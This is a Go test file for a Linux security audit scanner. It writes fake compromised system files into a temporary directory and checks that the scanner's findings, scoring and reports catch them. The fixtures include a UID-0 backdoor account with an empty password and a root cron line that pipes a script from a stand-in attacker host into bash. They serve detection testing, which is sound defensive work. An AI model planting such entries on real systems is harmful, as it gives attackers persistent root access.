package scan

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"mtime.com/linux_Sentinel_Sec/internal/config"
	"mtime.com/linux_Sentinel_Sec/internal/fsutil"
	"mtime.com/linux_Sentinel_Sec/internal/model"
	"mtime.com/linux_Sentinel_Sec/internal/report"
)

func TestRunEndToEnd(t *testing.T) {
	dir := t.TempDir()
	write := func(logical, content string) {
		p := filepath.Join(dir, filepath.FromSlash(logical))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	write("etc/passwd", "root:x:0:0:root:/root:/bin/bash\nbackdoor:x:0:0::/root:/bin/bash\n")
	write("etc/shadow", "root:$6$salt$hash:19000:0:99999:7:::\nbackdoor::19000:0:99999:7:::\n")
	write("etc/crontab", "*/5 * * * * root curl http://evil.example/x.sh | bash\n")
	write("etc/ssh/sshd_config", "PermitRootLogin yes\n")

	cfg := config.Default()
	cfg.RecentDays = 7
	rep := Run(Options{
		Root: fsutil.NewRoot(dir),
		Cfg:  cfg,
		Only: []string{"account", "ssh", "persistence"},
		Now:  time.Now(),
	})

	if rep.Meta.Hostname == "" {
		t.Errorf("主机名不应为空")
	}
	if rep.Summary.Critical < 3 || rep.Summary.High < 1 {
		t.Errorf("汇总异常: %+v", rep.Summary)
	}
	if rep.Score > 20 {
		t.Errorf("失陷样本评分应很低，实际 %d", rep.Score)
	}
	if len(rep.Stats) != 3 {
		t.Errorf("应只运行 3 个检查项，实际 %d", len(rep.Stats))
	}
	// 检查结果按严重度排序。
	for i := 1; i < len(rep.Findings); i++ {
		if rep.Findings[i-1].Severity.Order() > rep.Findings[i].Severity.Order() {
			t.Fatalf("发现项未按严重度排序: %v 在 %v 之前", rep.Findings[i-1].Severity, rep.Findings[i].Severity)
		}
	}
	// ID 唯一。
	ids := map[string]bool{}
	for _, f := range rep.Findings {
		if ids[f.ID] {
			t.Errorf("发现项 ID 重复: %s", f.ID)
		}
		ids[f.ID] = true
	}

	// 输出文件。
	jsonPath := filepath.Join(dir, "out", "r.json")
	mdPath := filepath.Join(dir, "out", "r.md")
	if err := os.MkdirAll(filepath.Dir(jsonPath), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := report.WriteJSON(jsonPath, rep); err != nil {
		t.Fatalf("写 JSON: %v", err)
	}
	if err := report.WriteMarkdown(mdPath, rep); err != nil {
		t.Fatalf("写 Markdown: %v", err)
	}
	md, err := os.ReadFile(mdPath)
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{"# linux_Sentinel_Sec 巡检报告", "风险清单", "ATT&CK"} {
		if !strings.Contains(string(md), want) {
			t.Errorf("Markdown 缺少内容: %s", want)
		}
	}
	js, err := os.ReadFile(jsonPath)
	if err != nil {
		t.Fatal(err)
	}
	var decoded model.Report
	if err := json.Unmarshal(js, &decoded); err != nil {
		t.Fatalf("JSON 反序列化失败: %v", err)
	}
	if decoded.Score != rep.Score || len(decoded.Findings) != len(rep.Findings) {
		t.Errorf("JSON 内容与报告不一致: score=%d findings=%d", decoded.Score, len(decoded.Findings))
	}
}

func TestSelect(t *testing.T) {
	if !Select("account", nil, nil) {
		t.Error("空过滤应全部选中")
	}
	if Select("account", []string{"ssh"}, nil) {
		t.Error("only 未命中应跳过")
	}
	if Select("account", nil, []string{"account"}) {
		t.Error("skip 命中应跳过")
	}
}

func TestSeverityFilter(t *testing.T) {
	rep := &model.Report{Findings: []model.Finding{
		{ID: "A", Severity: model.Info},
		{ID: "B", Severity: model.High},
	}}
	_ = rep
	if model.High.Order() >= model.Info.Order() {
		t.Error("排序权重错误")
	}
}
